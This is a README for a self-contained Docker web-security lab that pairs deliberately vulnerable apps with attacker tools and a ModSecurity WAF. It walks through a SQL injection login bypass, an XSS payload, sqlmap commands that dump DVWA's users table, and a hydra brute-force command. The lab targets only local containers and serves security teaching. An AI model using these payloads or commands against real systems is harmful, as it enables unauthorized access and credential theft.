# Docker Hacking Lab

A self-contained, throwaway web security homelab in a single `docker-compose.yml`. Spin up deliberately vulnerable web apps, an attacker container, an automated scanner, and a ModSecurity WAF on an isolated private Docker network—all bound to `127.0.0.1`.

> **Ethical Use Only:** Everything in this repository targets deliberately vulnerable containers running locally on your own machine. Never run these tools or payloads against systems you do not own or have explicit written authorization to test.

## Architecture

```mermaid
flowchart LR
    Host["Host Browser (127.0.0.1)"]
    Host -->|":3000 (undefended)"| JuiceShop["juiceshop (OWASP Juice Shop)"]
    Host -->|":3080 (defended)"| WAF["waf (Nginx + OWASP CRS)"]
    Host -->|":8081 (undefended)"| DVWA["dvwa (DVWA PHP/MySQL)"]
    WAF -->|"proxied after inspection"| JuiceShop

    subgraph Net["Private Docker Bridge Network: hacklab_lab"]
        Kali["kali (Attacker Toolbox)"]
        ZAP["zap / zap-full (On-Demand Scanner)"]
        JuiceShop
        WAF
        DVWA
        Kali -->|"nmap, whatweb, nikto, sqlmap, hydra"| JuiceShop
        Kali -->|"recon & exploitation"| DVWA
        ZAP -->|"passive / active scan"| JuiceShop
    end
```

| Container  | Role                                  | Access / Output             |
|------------|---------------------------------------|-----------------------------|
| `juiceshop`| Vulnerable modern web app (undefended)| `http://localhost:3000`     |
| `dvwa`     | Vulnerable PHP/MySQL web app          | `http://localhost:8081`     |
| `waf`      | Same Juice Shop behind ModSecurity CRS| `http://localhost:3080`     |
| `kali`     | Attacker toolbox                      | `docker exec -it kali bash` |
| `zap`      | Passive scanner (on demand)           | Writes to `reports/`        |
| `zap-full` | Active scanner (on demand, slower)    | Writes to `reports/`        |

All services share the private bridge network `hacklab_lab` and resolve each other by service name (`juiceshop`, `dvwa`, `waf`). Published ports are bound strictly to `127.0.0.1`, keeping the vulnerable apps unreachable from your LAN.

`waf` is Nginx running the OWASP Core Rule Set (CRS) in front of the *same* `juiceshop` container. Because port `3000` remains directly exposed alongside `3080`, you can fire identical payloads at both ports and observe defense-in-depth behavior side by side.

> **Interactive Field Guide:** A standalone visual walkthrough with copyable commands is included in [`docs/index.html`](docs/index.html) (open it locally in a browser or publish it via GitHub Pages from `main` → `/docs`).

---

## 1. Quick Start

**Prerequisites:** Docker Desktop (WSL2 backend on Windows) or Docker Engine with Docker Compose v2.

```bash
docker compose up -d --build
docker compose ps
```

The first run downloads a few GB of container images (the Kali image is the largest). Idle RAM usage is roughly 1.5–2 GB.

### One-Time DVWA Setup

1. Open `http://localhost:8081/setup.php` and click **Create / Reset Database**.
2. Log in with `admin` / `password`.
3. Navigate to **DVWA Security**, set it to **Low**, and click **Submit**.

---

## 2. Lab Walkthrough

### Step 1: Reconnaissance (Kali)

```bash
docker exec -it kali bash
nmap -sV juiceshop dvwa
whatweb http://juiceshop:3000 http://dvwa
nikto -h http://dvwa
```

Map exposed ports, fingerprint frameworks/servers, and enumerate common misconfigurations across the internal lab network.

### Step 2: SQL Injection Login Bypass (Juice Shop)

Open `http://localhost:3000/#/login` and submit:
- **Email:** `' OR 1=1--`
- **Password:** anything

You are authenticated as the administrator because user input is concatenated directly into a SQL query.

### Step 3: Cross-Site Scripting / XSS (Juice Shop)

Enter the following into the Juice Shop search bar:

```html
<iframe src="javascript:alert(`xss`)">
```

> Use backticks around `xss` rather than single quotes—Juice Shop passes the search term through SQLite first, and a bare `'` triggers a 500 error before the payload renders.

### Step 4: Automated SQL Injection with `sqlmap` (DVWA)

Copy your logged-in `PHPSESSID` cookie from browser DevTools (`Application` → `Cookies`), then run from inside `kali`:

```bash
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PASTE_HERE; security=low" --batch --dbs
```

To dump the `users` table:

```bash
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PASTE_HERE; security=low" --batch -D dvwa -T users --dump
```

### Step 5: Password Brute Force with Hydra (DVWA)

```bash
hydra -l admin -P /loot/passwords.txt dvwa \
  http-get-form "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=PASTE_HERE; security=low:F=Username and/or password incorrect."
```

> **Notes:**
> - Keep `H=Cookie\: ...` **before** `F=<failure string>`. Hydra 9.x rejects `F=...:H=...` with `no valid optional parameter type given: F`.
> - Ensure `PHPSESSID` belongs to an **authenticated** DVWA session (`DevTools` → `Application` → `Cookies`) — an unauthenticated session redirects to `login.php`, causing false positives instead of matching only `admin:password`.

### Step 6: Automated Scanning with OWASP ZAP (Host)

```bash
docker compose --profile scan run --rm zap             # fast passive baseline
# or:
docker compose --profile scan-full run --rm zap-full    # slower active scan
```

Open `reports/juiceshop-report.html` (baseline) or `reports/juiceshop-full-report.html` (active) in your browser. The baseline scan only inspects traffic passively (mostly missing headers), whereas the active scan actively probes endpoints for injection and XSS vulnerabilities.

*(On Linux/macOS/WSL, if ZAP cannot write to `/zap/wrk`, run `chmod 777 reports`.)*

---

## 3. Undefended vs. WAF Comparison

Repeat Steps 2 and 3 against the WAF-protected endpoint on port **3080** (`http://localhost:3080`):

1. **SQLi login bypass (`http://localhost:3080/#/login`):**
   - Email: `' OR 1=1--`, Password: anything
   - **Result:** `403 Forbidden` from ModSecurity before the request reaches Juice Shop.
2. **XSS (`http://localhost:3080` search bar):**
   - Payload: `<iframe src="javascript:alert(`xss`)">`
   - **Result:** `403 Forbidden` instead of executing the script.

**Key takeaway:** Port `3000` exposes the vulnerable app directly; port `3080` places a WAF in front of the *exact same* unpatched container. A WAF provides defense in depth by blocking known attack patterns, buying time while the underlying code is fixed (parameterized queries, contextual output encoding, rate limiting, and MFA).

To inspect WAF enforcement logs:

```bash
docker compose logs waf | grep -i access
# Windows PowerShell:
docker compose logs waf | Select-String Access
```

---

## 4. Useful Commands

```bash
docker compose logs -f juiceshop        # watch target logs live
docker compose logs -f waf              # watch WAF allow/block decisions
docker compose restart juiceshop        # reset Juice Shop to a clean state
docker compose down                     # stop and remove containers/network
docker compose down --rmi all -v        # full cleanup (images + volumes)
docker network inspect hacklab_lab      # inspect container IPs
```

### Pinned Image Digests

All base images in `docker-compose.yml` are pinned by `@sha256` digest so the lab remains reproducible over time. To upgrade an image intentionally, pull the newer tag, read its digest with:

```bash
docker image inspect <image> --format '{{index .RepoDigests 0}}'
```

and replace the digest in `docker-compose.yml`.

---

## 5. Resource Tuning & Troubleshooting

- **Reducing memory usage:** Stop containers you aren't using (`docker compose stop dvwa`). On Windows with WSL2, you can cap memory in `%UserProfile%\.wslconfig`:
  ```ini
  [wsl2]
  memory=6GB
  ```
  Then run `wsl --shutdown` and restart Docker Desktop.
- **WAF doesn't block requests on port 3080:** Verify `PARANOIA` and check logs:
  ```bash
  docker compose exec waf env | grep PARANOIA
  docker compose logs waf
  ```
  Raise enforcement by setting `PARANOIA=2` (valid OWASP CRS levels are `1`–`4`) under `waf.environment` in `docker-compose.yml`, then run `docker compose up -d waf`.
- **Port 3080 shows an Nginx upstream error:** `waf` waits on Juice Shop's healthcheck, but if it starts too early, run `docker compose restart waf`.
- **Port 3080 returns 403s during normal browsing:** Juice Shop's Socket.IO polling transport sends `POST` bodies with `Content-Type: text/plain`, triggering CRS rule `920420`. [`waf/REQUEST-000-custom-exclusions.conf`](waf/REQUEST-000-custom-exclusions.conf) disables rule `920420` strictly for `/socket.io/`. After editing it, apply changes with `docker compose up -d --force-recreate waf`.
- **Port conflict on 3080:** Change the host port in `docker-compose.yml` (e.g. `"127.0.0.1:3090:8080"`) and run `docker compose up -d`.

---

## License

This project is licensed under the [MIT License](LICENSE).
